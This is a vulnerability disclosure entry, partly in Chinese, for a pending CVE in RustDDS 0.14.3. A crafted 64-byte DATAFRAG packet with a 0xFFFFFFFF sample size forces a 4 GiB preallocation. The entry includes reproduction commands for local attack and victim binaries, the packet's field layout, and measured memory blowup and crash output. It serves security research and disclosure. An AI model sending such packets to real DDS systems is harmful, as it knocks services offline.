# PENDING: RustDDS 0.14.3 (0.15.1 master verified) — DATAFRAG declared data_size drives full preallocation (single packet 4 GiB) (V-01)

| Item | Details |
|---|---|
| CVE ID | Pending (not assigned) |
| Application form | `new_vul/rustdds/disclosure/V-01-cveform.md` |
| Application status | Prepared; submission pending (form marked 待提交) |
| Findings covered | V-01 |
| Affected product | RustDDS 0.14.3 (0.15.1 master verified) |
| Vulnerability details | `Detail.md` |
| Proof of concept | `POC/` |

> Placeholder entry for a pending CVE application: the directory name deliberately carries no CVE ID.
> The original form is copied to `CVE-request.md`; PoC artifacts are under `POC/`. Paths inside the reproduction commands refer to the audit tree.

RustDDS's RTPS DATAFRAG reassembly allocates the full reassembly buffer from the submessage's declared data_size before any fragment data has been validated. When the first fragment of a sequence number arrives, AssemblyBuffer::new performs a capacity allocation of data_size followed by a zero fill, committing the declared size as physical memory, while the deserialization checks bound only fragment_size and the payload's upper size, never data_size itself.

## Reproduction

### 环境

- 平台：Linux（实测 ARM64 Ubuntu 24.04，rustc 1.99.1；要求 1.88+，需 ~/.cargo/bin 在 PATH）
- 对象：RustDDS 0.14.3（crates.io 固定版本，零依赖零修改）
- 隔离：domain 87 + 仅 127.0.0.1；victim 以 ulimit -v 2GiB 与 timeout 包裹
- 本整理不改变复现口径，命令均出自原始摘要与 repro.sh

### 构建

cd harness && cargo build --release        # 绝大多数模式
cd harness && cargo build                 # 需 debug 受害者的模式（v4panic）
## 或直接 bash repro.sh <mode>，脚本会自动构建并起 victim

### 复现

**复现步骤**
```bash
cd /root/dds-audit/rustdds/harness
# 终端 1: victim（8GB 地址空间上限防宿主机伤害）
(ulimit -v 8388608; ./target/release/victim 35 > /tmp/v.log 2>&1 &)
# 终端 2: 攻击（单包）
./target/release/attack v1 1 4294967295 8
# 或 攻击（放大，100 个不同 writer_sn）
./target/release/attack v1 100 4294967295 8
```
攻击报文: 64 字节 UDP。RTPS 头(prefix=0xAABB…, 任意) + DATA_FRAG(readerId=000003.c7 内置 SEDP 公 publication reader, writerId=000003.c2, writerSN=1, fragmentStartingNum=1, fragmentsInSubmessage=1, fragmentSize=8, sampleSize=0xFFFFFFFF, payload=8B CDR 封装)。

### 预期输出

**证据（2026-10-24 实测，ARM64 Ubuntu 24.04, rustdds 0.14.3 release 构建）**
- **实验组单包**: victim RSS 时间序列 `10,944 KB (tick3) → 81,764 KB (tick4) → 4,205,256 KB (tick5)` 并持续驻留（≥20s 未被 GC 释放）。**放大系数 ≈ 65,700 倍**。
- **实验组 100 包**（ulimit -v 8GB）: victim 进程 abort——
  ```
  memory allocation of 4294967295 bytes failed
  ```
  进程死亡（可用性完全丧失）。
- **对照组**（同样报文仅 `sampleSize=1,000,000`）: RSS 稳定 10,932 KB，无异常 → 排除"任何 DATAFRAG 都会触发"的假阳性。
- 探针流量（每 500ms 一次的正常 pub/sub）持续到达 → 事件循环未挂死，纯内存放大。

## Files

| File | Purpose |
|---|---|
| `CVE-request.md` | Copy of the CVE application form |
| `POC/Cargo.lock` | artifact |
| `POC/Cargo.toml` | configuration |
| `POC/src/lib.rs` | injector / reproduction script |
| `POC/src/bin/attack.rs` | injector / reproduction script |
| `POC/src/bin/victim.rs` | injector / reproduction script |
